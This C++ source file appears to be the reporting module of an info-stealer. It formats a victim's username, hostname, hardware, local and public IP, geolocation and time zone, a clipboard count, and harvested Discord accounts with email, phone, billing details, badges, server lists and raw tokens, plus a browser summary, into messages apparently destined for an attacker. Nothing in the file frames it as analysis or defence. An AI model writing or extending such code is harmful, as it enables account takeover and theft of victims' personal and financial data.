#include "report.h"
#include "sysinfo.h"
#include "geo.h"
#include "clipboard.h"

std::string BuildSpark(const SysData& s, const Geo& g) {
    std::string pip = g.query.empty() ? "n/a" : g.query;
    std::string tz = g.tz.empty() ? "n/a" : g.tz;
    std::string geo = "n/a";
    if (!g.query.empty() || !g.city.empty()) {
        std::string city = g.city.empty() ? "?" : g.city;
        std::string reg = g.region.empty() ? "?" : g.region;
        std::string c = g.country.empty() ? "?" : g.country;
        geo = city + ", " + reg + " (" + c + ")";
        if (!g.zip.empty()) geo += " " + g.zip;
    }

    std::string r;
    r += "\xE2\x9A\xA1" "Spark Report" "\xE2\x9A\xA1" "\n\n";
    r += "\xF0\x9F\x91\xA4" " " + s.user + "\n";
    r += "  \xE2\x80\xA2" " Hostname: " + s.host + "\n";
    r += "  \xE2\x80\xA2" " OS: " + s.os + "\n";
    r += "  \xE2\x80\xA2" " CPU: " + s.cpu + "\n";
    r += "  \xE2\x80\xA2" " RAM: " + s.ram + "\n";
    r += "  \xE2\x80\xA2" " Uptime: " + s.uptime + "\n";
    r += "  \xE2\x80\xA2" " Local IP: " + s.lip + "\n\n";
    r += "\xF0\x9F\x8C\x8E" " Network\n";
    r += "  \xE2\x80\xA2" " Public IP: " + pip + "\n";
    r += "  \xE2\x80\xA2" " Geolocation: " + geo + "\n";
    r += "  \xE2\x80\xA2" " TimeZone: " + tz;
    return r;
}

std::string BuildClip(const std::string& cb) {
    return "\xF0\x9F\x93\x8B" "Clipboard" "\xF0\x9F\x93\x8B" "\n  \xE2\x80\xA2 Items "
         + std::to_string(ClipItems(cb));
}

std::string BuildTokenMsg(const std::vector<DiscordHit>& hits) {
    std::string r = "\xF0\x9F\x94\x91" "Discord Tokens" "\xF0\x9F\x94\x91" "\n";
    if (hits.empty()) {
        r += "  \xE2\x80\xA2" " No valid token found";
        return r;
    }
    for (size_t i = 0; i < hits.size(); i++) {
        const DiscordHit& h = hits[i];
        if (i > 0) r += "\n";
        r += "  \xE2\x80\xA2" " [" + h.client + "] " + h.username;
        if (!h.id.empty()) r += " (" + h.id + ")\n";
        else r += "\n";
        r += "    Email: " + h.email + " | Phone: " + h.phone + "\n";
        r += "    Nitro: " + h.nitro + " | Badges: " + h.badges + "\n";
        r += "    Billing: " + h.billing + "\n";
        std::string g = h.guilds.empty() ? "None" : h.guilds;
        size_t gp = 0;
        while ((gp = g.find('\n', gp)) != std::string::npos) {
            g.replace(gp, 1, "\n    ");
            gp += 5;
        }
        r += "    HQ Guilds:\n    " + g + "\n";
        r += "    Token: " + h.token;
    }
    return r;
}

std::string BuildBrowserMsg(const BrowserOut& b) {
    return b.summary;
}
